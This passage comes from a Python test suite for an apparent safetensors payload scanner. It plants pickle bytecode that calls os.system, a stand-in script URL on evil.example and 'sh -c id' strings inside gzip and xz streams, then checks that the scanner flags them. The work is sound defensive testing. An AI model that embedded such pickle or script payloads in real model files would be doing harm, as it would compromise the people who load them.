        big_res["complete"]
        and not big_res["detector_complete"]
        and "lane sample truncated" in big_res["detector_limits"]
        and (
            "byte-plane sample truncated" in big_res["detector_limits"]
            or "bit-plane per-tensor limit" in big_res["detector_limits"]
        ),
    )
    mid_res = inspect(make(root, "detcom-mid", "F32", [4096], base))
    check(
        "byte-plane sampling limit is reported",
        "byte-plane sample truncated" in mid_res["detector_limits"],
    )
    rngf16 = random.Random(12)
    f16_big = struct.pack("<32768e", *[rngf16.gauss(0, 0.02) for _ in range(32768)])
    f16_res = inspect(make(root, "detcom-f16", "F16", [32768], f16_big))
    check(
        "element bit-plane sampling limit is reported",
        "bit-plane per-tensor sample" in f16_res["detector_limits"],
    )

    # Pickle soundness: benign builtins, invalid args, underflow, missing marks.
    for label, pk in (
        ("builtins set constructor", b"\x80\x04cbuiltins\nset\n)R."),
        (
            "REDUCE with non-tuple args",
            b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x04echoR.",
        ),
        ("stack underflow", b"\x80\x04R."),
        ("missing mark", b"\x80\x04o."),
    ):
        payload = bytearray(base)
        payload[1000 : 1000 + len(pk)] = pk
        got = rules(inspect(make(root, f"pk-{label.split()[0]}", "F32", [64, 64], bytes(payload))))
        check(f"{label} is not critical", got.get("safetensors-payload-pickle") is None)

    # Repeated memoized dangerous globals stay bounded and still classify correctly.
    parts = [b"\x80\x04", b"\x8c\x02os", b"\x8c\x06system", b"\x93", b"q\x00"]
    for _ in range(500):
        parts += [b"h\x00", b"\x8c\x04echo", b"\x85", b"R", b"0"]
    parts.append(b".")
    stress = b"".join(parts)
    payload = bytearray(base)
    payload[1000 : 1000 + len(stress)] = stress
    got = rules(inspect(make(root, "pk-memo-stress", "F32", [64, 64], bytes(payload))))
    check(
        "memoized dangerous global stress is critical",
        got.get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Same-detail severity upgrade survives deduplication.
    issues = _Issues()
    issues.add("r", "medium", "same", "")
    issues.add("r", "high", "same", "")
    check(
        "same-detail severity upgrade is retained",
        any(f["severity"] == "high" for f in issues.result()),
    )

    # Truncated/implausible format headers do not produce high findings.
    for label, blob in (
        ("truncated ELF", elf64()[:40]),
        (
            "Mach-O sizeofcmds past buffer",
            b"\xcf\xfa\xed\xfe"
            + struct.pack("<IIIIII", 0x01000007, 3, 2, 1, 0x100, 0)
            + struct.pack("<II", 1, 8)
            + b"\0" * 8,
        ),
        (
            "zstd block past buffer",
            b"\x28\xb5\x2f\xfd"
            + b"\x00"
            + b"\x00"
            + (1000 << 3).to_bytes(3, "little")
            + b"\x00" * 3,
        ),
        ("7z bad CRC", b"7z\xbc\xaf\x27\x1c" + b"\x00\x04" + b"\xff\xff\xff\xff" + b"\0" * 20),
        (
            "SQLite bad page size",
            b"SQLite format 3\x00" + b"\0" * 16 + b"\x00\x00" + b"\x01\x01" + b"\0" * 76,
        ),
    ):
        payload = bytearray(base[:1000]) + blob
        got = rules(
            inspect(
                make(root, f"neg-{label.split()[0]}", "F32", [len(payload) // 4], bytes(payload))
            )
        )
        check(
            f"{label} is not a high finding",
            not any(f["severity"] in ("high", "critical") for f in got.values()),
        )

    # Pickle: invalid operation before a dangerous call downgrades critical.
    malformed = b"\x80\x040\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    payload = bytearray(base)
    payload[1000 : 1000 + len(malformed)] = malformed
    check(
        "malformed POP before dangerous call is not critical",
        rules(inspect(make(root, "pk-badpop", "F32", [64, 64], bytes(payload)))).get(
            "safetensors-payload-pickle"
        )
        is None,
    )
    for label, pk in (
        ("STOP with extra stack", b"\x80\x04NN."),
        ("APPEND to dict", b"\x80\x04}Na."),
        ("DICT with odd items", b"\x80\x04(N}."),
    ):
        payload = bytearray(base)
        payload[1000 : 1000 + len(pk)] = pk
        check(
            f"{label} is not critical",
            rules(
                inspect(make(root, f"pk-{label.split()[0]}", "F32", [64, 64], bytes(payload)))
            ).get("safetensors-payload-pickle")
            is None,
        )
    long_arg = (
        b"\x80\x04\x8c\x02os\x8c\x06system\x93X" + struct.pack("<I", 600) + b"a" * 600 + b"\x85R."
    )
    payload = bytearray(base)
    payload[1000 : 1000 + len(long_arg)] = long_arg
    check(
        "long unrelated argument does not hide dangerous call",
        rules(inspect(make(root, "pk-longarg", "F32", [64, 64], bytes(payload))))
        .get("safetensors-payload-pickle", {})
        .get("severity")
        == "critical",
    )

    # Constant float tensors must not produce text findings in lanes or bit planes.
    for dtype, data in (
        ("F32", struct.pack("<128f", *([1.0] * 128))),
        ("F16", struct.pack("<128e", *([1.0] * 128))),
        ("BF16", struct.pack("<128H", *([0x3F80] * 128))),
        ("F64", struct.pack("<128d", *([1.0] * 128))),
    ):
        got = inspect(make(root, f"const-{dtype}", dtype, [128], data))
        check(f"constant {dtype} tensor raises no finding", not got["findings"])

    # Text severity follows the tensor dtype: U8 is low, float is medium.
    text_run = bytes(0x21 + (i * 13) % 70 for i in range(100))
    u8_payload = text_run + b"\0" * (4096 - len(text_run))
    got = rules(inspect(make(root, "text-u8", "U8", [4096], u8_payload)))
    check(
        "long text in U8 tensor is low",
        got.get("safetensors-payload-text", {}).get("severity") == "low",
    )
    payload = bytearray(base)
    payload[1000 : 1000 + len(text_run)] = text_run
    got = rules(inspect(make(root, "text-f32", "F32", [64, 64], bytes(payload))))
    check(
        "long text in F32 tensor is medium",
        got.get("safetensors-payload-text", {}).get("severity") == "medium",
    )

    # Dense pickle candidate flood bounds validation calls and reports one budget notice.
    calls = []
    real_classify = wp._classify_pickle_detail

    def counting_classify(*args, **kwargs):
        calls.append(1)
        return real_classify(*args, **kwargs)

    flood_pk = (b"\x80\x04" + b"N" * 10) * 2000
    with (
        budget_env("full"),
        mock.patch.object(wp, "_classify_pickle_detail", side_effect=counting_classify),
    ):
        pk_flood = inspect(make(root, "pk-flood", "U8", [len(flood_pk)], flood_pk))
    budget_hits = [f for f in pk_flood["findings"] if f["rule"] == "safetensors-payload-budget"]
    check(
        "pickle candidate flood bounds validation calls",
        len(calls) <= 256 and len(calls) > 0 and len(budget_hits) == 1,
    )

    # Explicit detector limits for truncated pickle, gzip output, and tensor cap.
    trunc_pk = b"\x80\x04\x8e" + struct.pack("<Q", 70000) + b"A" * 70000
    with budget_env("full"):
        trunc_res = inspect(make(root, "pk-trunc", "U8", [len(trunc_pk)], trunc_pk))
    check(
        "pickle input truncation is reported",
        "pickle input truncated" in trunc_res["detector_limits"],
    )
    gz_big = gzip.compress(b"A" * 70000)
    payload = bytearray(base)
    payload[1000 : 1000 + len(gz_big)] = gz_big
    gz_res = inspect(make(root, "gz-big", "F32", [64, 64], bytes(payload)))
    check(
        "gzip output truncation is reported",
        "gzip output truncated" in gz_res["detector_limits"],
    )
    many = {"__metadata__": {"format": "pt"}}
    for i in range(4100):
        many[f"t{i}"] = {"dtype": "F32", "shape": [0], "data_offsets": [0, 0]}
    many["w"] = {"dtype": "U8", "shape": [16], "data_offsets": [0, 16]}
    raw = json.dumps(many).encode()
    many_path = root / "many.safetensors"
    many_path.write_bytes(struct.pack("<Q", len(raw)) + raw + b"\0" * 16)
    many_res = inspect(many_path)
    check(
        "tensor cap is detected before collection",
        "tensor limit exceeded" in many_res["detector_limits"]
        and not many_res["complete"]
        and "safetensors-payload-unreferenced" not in rules(many_res),
    )

    # Auxiliary tail read failure makes the scan unavailable and prevents completion.
    aux_path = make(root, "auxfail", "F32", [64, 64], base)
    haux, iaux = read_safetensors(aux_path)
    aux_calls = {"n": 0}
    real_open3 = builtins.open

    class AuxFail:
        def __init__(self, inner):
            self._inner = inner

        def read(self, n=-1):
            aux_calls["n"] += 1
            if aux_calls["n"] >= 2:
                raise OSError("aux read failed")
            return self._inner.read(n)

        def __getattr__(self, name):
            return getattr(self._inner, name)

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return self._inner.__exit__(*args)

    def aux_open(path, mode="rb", *args, **kwargs):
        inner = real_open3(path, mode, *args, **kwargs)
        if os.fspath(path) == os.fspath(aux_path) and "b" in mode:
            return AuxFail(inner)
        return inner

    with mock.patch.object(wp, "_open_regular", side_effect=aux_open):
        aux_res = inspect_safetensors_payload(aux_path, haux, iaux)
    check(
        "auxiliary read failure is unavailable and incomplete",
        aux_res["status"] == "unavailable"
        and not aux_res["complete"]
        and aux_res["manifest"] is None
        and "safetensors-payload-unavailable" in rules(aux_res),
    )

    # Manifest invariance: tensor order and zero-length tensors; byte change alters it.
    def manifest_file(name, order, extra_zero=False, mutate=False):
        payload = bytearray(struct.pack("<2f", 1.0, 2.0))
        if mutate:
            payload[0] ^= 1
        header = {"__metadata__": {"format": "pt"}}
        entries = {
            "a": {"dtype": "F32", "shape": [1], "data_offsets": [0, 4]},
            "b": {"dtype": "F32", "shape": [1], "data_offsets": [4, 8]},
        }
        if extra_zero:
            entries["z"] = {"dtype": "F32", "shape": [0], "data_offsets": [8, 8]}
        for key in order:
            header[key] = entries[key]
        raw = json.dumps(header).encode()
        path = root / f"manifest-{name}.safetensors"
        path.write_bytes(struct.pack("<Q", len(raw)) + raw + bytes(payload))
        return inspect(path)

    m1 = manifest_file("one", ["a", "b"])
    m2 = manifest_file("two", ["b", "a"])
    mz = manifest_file("zero", ["a", "b", "z"], extra_zero=True)
    mm = manifest_file("mut", ["a", "b"], mutate=True)
    check(
        "manifest is invariant to tensor order", m1["complete"] and m1["manifest"] == m2["manifest"]
    )
    check(
        "zero-length tensor is included in a complete manifest",
        mz["complete"] and mz["manifest"] and mz["manifest"] != m1["manifest"],
    )
    check("changing one tensor byte changes the manifest", mm["manifest"] != m1["manifest"])

    # FRAME length: correct frame is critical; off-by-one frame is not.
    frame_ok = b"\x80\x04\x95\x16\x00\x00\x00\x00\x00\x00\x00\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    frame_legal = b"\x80\x04\x95\x15\x00\x00\x00\x00\x00\x00\x00\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    frame_bad = b"\x80\x04\x95\x30\x00\x00\x00\x00\x00\x00\x00\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    payload = bytearray(base)
    payload[1000 : 1000 + len(frame_ok)] = frame_ok
    check(
        "correct FRAME length dangerous pickle is critical",
        rules(inspect(make(root, "frame-ok", "F32", [64, 64], bytes(payload))))
        .get("safetensors-payload-pickle", {})
        .get("severity")
        == "critical",
    )
    payload = bytearray(base)
    payload[1000 : 1000 + len(frame_legal)] = frame_legal
    check(
        "unframed STOP after complete FRAME is legal",
        rules(inspect(make(root, "frame-legal", "F32", [64, 64], bytes(payload))))
        .get("safetensors-payload-pickle", {})
        .get("severity")
        == "critical",
    )
    payload = bytearray(base)
    payload[1000 : 1000 + len(frame_bad)] = frame_bad
    check(
        "FRAME beyond available input is not critical",
        rules(inspect(make(root, "frame-bad", "F32", [64, 64], bytes(payload)))).get(
            "safetensors-payload-pickle"
        )
        is None,
    )

    # Direct interpreter tests: an invalid operation before a dangerous call blocks critical.
    from types import SimpleNamespace

    def op(name, arg=None, pos=0):
        return (SimpleNamespace(name=name), arg, pos)

    tail = [
        op("SHORT_BINUNICODE", "os"),
        op("SHORT_BINUNICODE", "system"),
        op("STACK_GLOBAL"),
        op("SHORT_BINUNICODE", "echo"),
        op("TUPLE1"),
        op("REDUCE"),
        op("STOP"),
    ]
    has_call, dangerous, valid, _ = _pickle_analysis([op("PROTO", 4, 0)] + tail)
    check("valid dangerous opcode sequence is critical", has_call and dangerous and valid)
    invalid_prefixes = {
        "bad PROTO": [op("PROTO", 6, 0)],
        "negative BINPUT": [op("PROTO", 4, 0), op("NONE"), op("BINPUT", -1), op("POP")],
        "ADDITEMS frozenset": [
            op("PROTO", 4, 0),
            op("MARK"),
            op("FROZENSET"),
            op("MARK"),
            op("NONE"),
            op("ADDITEMS"),
            op("POP"),
        ],
        "REDUCE on string": [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "x"),
            op("EMPTY_TUPLE"),
            op("REDUCE"),
            op("POP"),
        ],
        "NEWOBJ on string": [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "x"),
            op("EMPTY_TUPLE"),
            op("NEWOBJ"),
            op("POP"),
        ],
        "NEWOBJ on function global": [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "os"),
            op("SHORT_BINUNICODE", "system"),
            op("STACK_GLOBAL"),
            op("EMPTY_TUPLE"),
            op("NEWOBJ"),
            op("POP"),
        ],
        "BUILD on string": [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "x"),
            op("NONE"),
            op("BUILD"),
            op("POP"),
        ],
        "BUILD on primitive": [op("PROTO", 4, 0), op("NONE"), op("NONE"), op("BUILD"), op("POP")],
        "READONLY_BUFFER on string": [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "x"),
            op("READONLY_BUFFER"),
            op("POP"),
        ],
        "READONLY_BUFFER on int": [
            op("PROTO", 4, 0),
            op("BININT1", 1),
            op("READONLY_BUFFER"),
            op("POP"),
        ],
        "DICT with list key": [
            op("PROTO", 4, 0),
            op("MARK"),
            op("EMPTY_LIST"),
            op("NONE"),
            op("DICT"),
            op("POP"),
        ],
        "ADDITEMS with list member": [
            op("PROTO", 4, 0),
            op("EMPTY_SET"),
            op("MARK"),
            op("EMPTY_LIST"),
            op("ADDITEMS"),
            op("POP"),
        ],
        "SETITEM with list key": [
            op("PROTO", 4, 0),
            op("EMPTY_DICT"),
            op("EMPTY_LIST"),
            op("NONE"),
            op("SETITEM"),
            op("POP"),
        ],
        "FROZENSET with list": [
            op("PROTO", 4, 0),
            op("MARK"),
            op("EMPTY_LIST"),
            op("FROZENSET"),
            op("POP"),
        ],
    }
    for label, prefix in invalid_prefixes.items():
        _hc, dng, val, _ev = _pickle_analysis(prefix + tail)
        check(
            f"invalid pickle op ({label}) blocks critical",
            not dng and not val,
        )

    # Interpreter stops at the first invalid opcode instead of walking a flood.
    class CountingOps(list):
        yielded = 0

        def __iter__(self):
            for item in super().__iter__():
                CountingOps.yielded += 1
                yield item

    flood_ops = CountingOps([op("PROTO", 4, 0), op("POP")] + [op("NONE")] * 5000 + tail)
    _hc, _dng, flood_valid, _ev = _pickle_analysis(flood_ops)
    check(
        "pickle interpreter stops after first invalid op",
        not flood_valid and CountingOps.yielded == 2,
    )

    # Constant F64 tensor with eight distinct printable representation bytes.
    periodic_f64 = bytes(range(0x21, 0x29)) * 16
    check(
        "periodic constant F64 tensor raises no finding",
        not inspect(make(root, "const-f64-periodic", "F64", [16], periodic_f64))["findings"],
    )

    # Standalone URL with a script extension is flagged by the raw scanner.
    url = b"https://evil.example/x.sh"
    payload = bytearray(base)
    payload[1000 : 1000 + len(url)] = url
    check(
        "standalone script URL is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "url", "F32", [64, 64], bytes(payload)))),
    )

    # Null metadata and oversized dimensions never receive a manifest.
    for label, hdr_extra in (
        (
            "null metadata",
            {"__metadata__": None, "w": {"dtype": "U8", "shape": [16], "data_offsets": [0, 16]}},
        ),
        (
            "oversized dimension",
            {
                "__metadata__": {"format": "pt"},
                "w": {"dtype": "U8", "shape": [0, 1 << 64], "data_offsets": [0, 0]},
                "x": {"dtype": "U8", "shape": [16], "data_offsets": [0, 16]},
            },
        ),
    ):
        raw = json.dumps(hdr_extra).encode()
        path = root / f"desc-{label.split()[0]}.safetensors"
        path.write_bytes(struct.pack("<Q", len(raw)) + raw + b"\0" * 16)
        res = inspect(path)
        check(f"{label} blocks manifest", not res["complete"] and res["manifest"] is None)

    # Early-return identity change: replacing a remote placeholder is detected.
    sparse_path = root / "sparse-swap.safetensors"
    sparse_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [8192], "data_offsets": [0, 8192]},
    }
    raw = json.dumps(sparse_hdr).encode()
    with open(sparse_path, "wb") as fh:
        fh.write(struct.pack("<Q", len(raw)) + raw)
        fh.truncate(8 + len(raw) + 8192)
    from repobeagle import fetch as rfetch2

    rfetch2._mark_header_only(sparse_path, sparse_path.stat())
    hsw, isw = read_safetensors(sparse_path)
    replacement = root / "sparse-swap.tmp"
    replacement.write_bytes(sparse_path.read_bytes())
    os.replace(replacement, sparse_path)
    sw_res = inspect_safetensors_payload(sparse_path, hsw, isw)
    check(
        "initial identity change on remote placeholder is detected",
        sw_res["status"] == "changed" and "safetensors-source-changed" in rules(sw_res),
    )
    # Early-return check: marker still matches at entry, then identity changes during inspection.
    early_path = root / "sparse-early.safetensors"
    raw = json.dumps(sparse_hdr).encode()
    with open(early_path, "wb") as fh:
        fh.write(struct.pack("<Q", len(raw)) + raw)
        fh.truncate(8 + len(raw) + 8192)
    rfetch2._mark_header_only(early_path, early_path.stat())
    he, ie = read_safetensors(early_path)
    from unittest import mock

    real_ranges_e = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(start, min(size, start + 4096))],
            "ok",
        )
        with mock.patch.object(wp, "_identity_changed", return_value=True):
            early_res = inspect_safetensors_payload(early_path, he, ie)
    finally:
        wp._allocated_ranges = real_ranges_e
    check(
        "early unmaterialized return verifies identity",
        early_res["status"] == "changed" and "safetensors-source-changed" in rules(early_res),
    )
    # Stale marker with restored mtime: actual allocated payload data overrides it.
    stale_path = root / "sparse-stale.safetensors"
    with open(stale_path, "wb") as fh:
        fh.write(struct.pack("<Q", len(raw)) + raw)
        fh.truncate(8 + len(raw) + 8192)
    rfetch2._mark_header_only(stale_path, stale_path.stat())
    st_before = stale_path.stat()
    with open(stale_path, "r+b") as fh:
        fh.seek(8 + len(raw))
        fh.write(b"X" * 32)
    os.utime(stale_path, ns=(st_before.st_atime_ns, st_before.st_mtime_ns))
    hst, ist = read_safetensors(stale_path)
    real_ranges_s = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: ([(start, size)], "ok")
        stale_res = inspect_safetensors_payload(stale_path, hst, ist)
    finally:
        wp._allocated_ranges = real_ranges_s
    check(
        "stale marker with restored mtime does not skip materialized data",
        stale_res["materialized"] and stale_res["status"] != "unmaterialized",
    )
    # Independent process: registry empty, durable sidecar marker still authorizes
    # even when xattr APIs are unavailable.
    rfetch2._HEADER_ONLY.clear()
    ident_stale = (
        stale_path.stat().st_dev,
        stale_path.stat().st_ino,
        stale_path.stat().st_size,
        stale_path.stat().st_mtime_ns,
        stale_path.stat().st_ctime_ns,
    )
    with mock.patch(
        "repobeagle.fetch.os.getxattr", create=True, side_effect=AttributeError("no xattr")
    ):
        check(
            "durable sidecar marker survives registry loss without xattr",
            rfetch2.is_header_only(stale_path, ident_stale),
        )
    # Missing xattr APIs fall back to the durable sidecar.
    with mock.patch(
        "repobeagle.fetch.os.setxattr", create=True, side_effect=AttributeError("no xattr")
    ):
        durable = rfetch2._mark_header_only(stale_path, stale_path.stat())
    check("missing setxattr API falls back to a durable sidecar", durable is True)
    # A stale sidecar must not block re-expansion on filesystems without xattr.
    reexpand = root / "sparse-reexpand.safetensors"
    reexpand_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [8192], "data_offsets": [0, 8192]},
    }
    reexpand_raw = json.dumps(reexpand_hdr).encode()
    reexpand.write_bytes(struct.pack("<Q", len(reexpand_raw)) + reexpand_raw)
    stale_sidecar = rfetch2._header_only_sidecar(reexpand)
    stale_sidecar.write_text("stale")
    with mock.patch(
        "repobeagle.fetch.os.setxattr", create=True, side_effect=AttributeError("no xattr")
    ):
        rfetch2._sparse_size(reexpand, 8 + len(reexpand_raw) + 8192)
    reexpand_st = reexpand.stat()
    check(
        "stale sidecar is replaced during re-expansion without xattr",
        reexpand_st.st_size == 8 + len(reexpand_raw) + 8192
        and stale_sidecar.read_text() == f"{reexpand_st.st_size}:{reexpand_st.st_mtime_ns}",
    )
    # A pre-existing predictable expansion temp name must not block expansion.
    legacy = root / "legacy-expand.safetensors"
    legacy_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [8192], "data_offsets": [0, 8192]},
    }
    legacy_raw = json.dumps(legacy_hdr).encode()
    legacy.write_bytes(struct.pack("<Q", len(legacy_raw)) + legacy_raw)
    legacy_tmp = legacy.with_name(legacy.name + ".repobeagle-expand")
    legacy_tmp.write_text("stale temp")
    rfetch2._sparse_size(legacy, 8 + len(legacy_raw) + 8192)
    check(
        "pre-existing expand temp does not block expansion",
        legacy.stat().st_size == 8 + len(legacy_raw) + 8192
        and legacy_tmp.read_text() == "stale temp",
    )
    # One failing file does not stop sibling materialization.
    mat_root = root / "materialize-siblings"
    mat_root.mkdir()
    bad_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [2048], "data_offsets": [0, 2048]},
    }
    bad_raw = json.dumps(bad_hdr).encode()
    bad_total = 8 + len(bad_raw) + 2048
    bad_payload = struct.pack("<Q", len(bad_raw)) + bad_raw + b"\0" * 2048
    good_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [2048], "data_offsets": [0, 2048]},
    }
    good_raw = json.dumps(good_hdr).encode()
    good_total = 8 + len(good_raw) + 2048
    good_payload = struct.pack("<Q", len(good_raw)) + good_raw + b"\0" * 2048
    pointer_tpl = "version https://git-lfs.github.com/spec/v1\noid sha256:{oid}\nsize {size}\n"
    bad_file = mat_root / "a-bad.safetensors"
    bad_file.write_text(pointer_tpl.format(oid="a" * 64, size=bad_total))
    good_file = mat_root / "b-good.safetensors"
    good_file.write_text(pointer_tpl.format(oid="b" * 64, size=good_total))
    rfetch2._header_only_sidecar(bad_file).mkdir()

    def fake_download(base, oid, size, timeout=30):
        suffix = "a" if oid.startswith("a") else "b"
        return f"https://cdn.example.test/{suffix}.safetensors", {}

    def fake_range(href, headers, start, end, timeout=30, expected_total=None, validators=None):
        data = bad_payload if href.endswith("/a.safetensors") else good_payload
        return data[start : end + 1], {"range_ignored": False}

    with (
        mock.patch("repobeagle.fetch.os.setxattr", create=True, side_effect=OSError("no xattr")),
        mock.patch.object(rfetch2, "_lfs_download", side_effect=fake_download),
        mock.patch.object(rfetch2, "_lfs_range", side_effect=fake_range),
    ):
        done = rfetch2.materialize_model_headers(mat_root, "https://huggingface.co/owner/model")
    check(
        "one failing materialization does not stop siblings",
        done == 1
        and bad_file.stat().st_size == 8 + len(bad_raw)
        and good_file.stat().st_size == good_total
        and rfetch2._header_only_sidecar(good_file).exists(),
    )
    # Dense zero payload <= 4096 bytes is inspected, never treated as unmaterialized.
    dense_zero = make(root, "dense-zero", "U8", [1024], b"\0" * 1024)
    rfetch2._mark_header_only(dense_zero, dense_zero.stat())
    hz, iz = read_safetensors(dense_zero)
    real_ranges_z = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: ([(start, size)], "ok")
        zres = inspect_safetensors_payload(dense_zero, hz, iz)
    finally:
        wp._allocated_ranges = real_ranges_z
    check(
        "dense small zero payload is not treated as a placeholder",
        zres["materialized"] and zres["status"] != "unmaterialized",
    )

    # XZ output truncation and gzip input truncation are reported.
    xz_big = lzma.compress(b"A" * 70000)
    xz_payload = b"\0" * 1000 + xz_big + b"\0" * 1000
    xz_res = inspect(make(root, "xz-big", "U8", [len(xz_payload)], xz_payload))
    check("xz output truncation is reported", "xz output truncated" in xz_res["detector_limits"])
    gz_rand = gzip.compress(random.Random(3).randbytes(70000))
    gz_payload = b"\0" * 1000 + gz_rand + b"\0" * 1000
    gz_res2 = inspect(make(root, "gz-rand", "U8", [len(gz_payload)], gz_payload))
    check(
        "gzip input truncation is reported and intact archive is still found",
        "gzip input truncated" in gz_res2["detector_limits"]
        and "safetensors-payload-archive" in rules(gz_res2),
    )
    nested = b"sh -c id " * 10
    gz_nested = gzip.compress(nested + random.Random(4).randbytes(70000))
    gz_nested_payload = b"\0" * 1000 + gz_nested + b"\0" * 1000
    gz_nested_res = inspect(
        make(root, "gz-nested-script", "U8", [len(gz_nested_payload)], gz_nested_payload)
    )
    xz_nested = lzma.compress(nested + random.Random(5).randbytes(70000))
    xz_nested_payload = b"\0" * 1000 + xz_nested + b"\0" * 1000
    xz_nested_res = inspect(
        make(root, "xz-nested-script", "U8", [len(xz_nested_payload)], xz_nested_payload)
    )
    check(
        "incompressible gzip/XZ over input ceiling still reports archive and nested script",
        "safetensors-payload-archive" in rules(gz_nested_res)
        and "safetensors-payload-script" in rules(gz_nested_res)
        and "safetensors-payload-archive" in rules(xz_nested_res)
        and "safetensors-payload-script" in rules(xz_nested_res),
    )

    def gz_with_fields(content, extra=None, fname=None, comment=None, fhcrc=False):
        base = gzip.compress(content, mtime=0)
        flags = 0
        fields = b""
        if extra is not None:
            flags |= 0x04
            fields += struct.pack("<H", len(extra)) + extra
        if fname is not None:
            flags |= 0x08
            fields += fname + b"\0"
        if comment is not None:
            flags |= 0x10
            fields += comment + b"\0"
        header = bytearray(base[:10])
        header[3] = flags
        if fhcrc:
            header[3] = flags | 0x02
            fields += struct.pack("<H", zlib.crc32(bytes(header) + fields) & 0xFFFF)
        return bytes(header) + fields + base[10:]

    def gz_raw_len(target, content):
        n = len(content)
        raw = b"\x01" + struct.pack("<HH", n, n ^ 0xFFFF) + content
        assert len(raw) == target
        header = b"\x1f\x8b\x08\x00" + b"\0" * 4 + b"\0\xff"
        return (
            header
            + raw
            + struct.pack(
                "<II",
                zlib.crc32(content) & 0xFFFFFFFF,
                len(content) & 0xFFFFFFFF,
            )
        )

    trailer_script = b"sh -c id " * 10
    for target in (65528, 65529, 65536, 65537):
        content = trailer_script + random.Random(20 + target).randbytes(
            target - 5 - len(trailer_script)
        )
        gz_t = gz_raw_len(target, content)
        t_payload = b"\0" * 100 + gz_t + b"\0" * 100
        t_res = inspect(make(root, f"gzip-trailer-len-{target}", "U8", [len(t_payload)], t_payload))
        check(
            f"gzip deflate length {target} keeps archive and script findings",
            "safetensors-payload-archive" in rules(t_res)
            and "safetensors-payload-script" in rules(t_res),
        )

    fextra = (
        b"\x1f\x8b\x08\x04"
        + b"\0" * 6
        + struct.pack("<H", 0xFFFF)
        + random.Random(8).randbytes(100)
    )
    fextra_raw_res = inspect(make(root, "gzip-fextra-raw", "U8", [len(fextra)], fextra))
    fextra_lane = bytearray(4 * 60000)
    for idx, ch in enumerate(fextra):
        fextra_lane[4 * (100 + idx)] = ch
    fextra_lane_res = inspect(
        make(root, "gzip-fextra-lane", "F32", [len(fextra_lane) // 4], bytes(fextra_lane))
    )
    check(
        "gzip FEXTRA header cannot manufacture archive finding",
        "safetensors-payload-archive" not in rules(fextra_raw_res)
        and "gzip input truncated" in fextra_raw_res["detector_limits"]
        and "safetensors-payload-archive" not in rules(fextra_lane_res)
        and "gzip input truncated" in fextra_lane_res["detector_limits"],
    )
    optional_script = b"sh -c id " * 10
    positive_optional = gz_with_fields(
        optional_script + b"A" * 200,
        extra=b"EX",
        fname=b"model.bin",
        comment=b"note",
        fhcrc=True,
    )
    positive_optional_res = inspect(
        make(root, "gzip-positive-optional", "U8", [len(positive_optional)], positive_optional)
    )
    bad_crc = bytearray(positive_optional)
    bad_crc[-8] ^= 0xFF
    bad_crc_res = inspect(make(root, "gzip-bad-crc", "U8", [len(bad_crc)], bytes(bad_crc)))
    check(
        "gzip optional header fields validate and bad trailer CRC is not an archive",
        "safetensors-payload-archive" in rules(positive_optional_res)
        and "safetensors-payload-script" in rules(positive_optional_res)
        and "safetensors-payload-archive" not in rules(bad_crc_res)
        and "safetensors-payload-script" in rules(bad_crc_res),
    )

    boundary_random = random.Random(11).randbytes(70000)
    boundary_variants = [
        ("plain", gz_with_fields(boundary_random)),
        ("fname", gz_with_fields(boundary_random, fname=b"model.bin")),
        (
            "fextra",
            gz_with_fields(boundary_random, extra=random.Random(12).randbytes(0xFFFF)),
        ),
    ]
    for label, blob in boundary_variants:
        distances = [65536, 65537, 65546, 65547]
        if label == "fextra":
            distances.append(32768)
        for chunk in (1 << 20, 1 << 19):
            for distance in distances:
                off = (1 << 20) - distance
                boundary_payload = bytearray(1300000)
                boundary_payload[off : off + len(blob)] = blob
                with mock.patch.object(wp, "SCAN_CHUNK", chunk):
                    boundary_res = inspect(
                        make(
                            root,
                            f"boundary-random-{label}-{distance}-{chunk}",
                            "U8",
                            [len(boundary_payload)],
                            bytes(boundary_payload),
                        )
                    )
                check(
                    f"gzip {label} distance={distance} chunk={chunk} reports archive",
                    "safetensors-payload-archive" in rules(boundary_res),
                )
    boundary_base = (1 << 20) - 65536
    for label, blob in (("gzip", gz_nested), ("xz", xz_nested)):
        for delta in (-1, 0, 1):
            for chunk in (1 << 20, 1 << 19):
                boundary_payload = bytearray(1200000)
                off = boundary_base + delta
                boundary_payload[off : off + len(blob)] = blob
                with mock.patch.object(wp, "SCAN_CHUNK", chunk):
                    boundary_res = inspect(
                        make(
                            root,
                            f"boundary-{label}-{delta}-{chunk}",
                            "U8",
                            [len(boundary_payload)],
                            bytes(boundary_payload),
                        )
                    )
                check(
                    f"{label} at window boundary delta={delta} chunk={chunk} reports archive and script",
                    "safetensors-payload-archive" in rules(boundary_res)
                    and "safetensors-payload-script" in rules(boundary_res),
                )

    # ZIP central-directory cap is reported even when the file is small.
    cap_eocd = b"PK\x05\x06" + struct.pack("<HHHHIIH", 0, 0, 1, 1, (1 << 20) + 1, 0, 0)
    cap_payload = b"\0" * (4096 - len(cap_eocd)) + cap_eocd
    cap_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [4096], "data_offsets": [0, 4096]},
    }
    raw = json.dumps(cap_hdr).encode()
    cap_path = root / "zipcap.safetensors"
    cap_path.write_bytes(struct.pack("<Q", len(raw)) + raw + cap_payload)
    cap_res = inspect(cap_path)
    check(
        "ZIP central directory cap is reported",
        "ZIP central directory exceeds cap" in cap_res["detector_limits"],
    )

